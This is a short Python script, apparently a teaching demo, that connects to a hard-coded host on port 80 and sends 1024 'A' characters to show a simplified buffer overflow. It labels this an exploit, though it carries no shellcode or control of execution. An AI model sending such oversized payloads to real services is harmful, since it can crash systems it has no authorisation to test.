import socket

target_host = " 10.0.0.1"
target_port = 80

#constructing the payload
buffer  = "A"*1024 #overflowing the buffer - buffer is a temporary memory for storing data before they are retrieved and processed 
try:
    # establishing a socket connection 
    s = socket.socket(socket.AF_INET,socket.SOCK_STREAM)
    s.connect((target_host,target_port))

    s.send(buffer.encode()) # sending the bufffer
    print("Exploit sent successfully.")

except Exception as e:
    print(f"Error sending exploit:{e}")

finally:
    s.close()

#script demonstrates a simplified scenario where a buffer overflow vulnerability is exploited by sending an oversized amount of data to overflow the targeted application's buffer
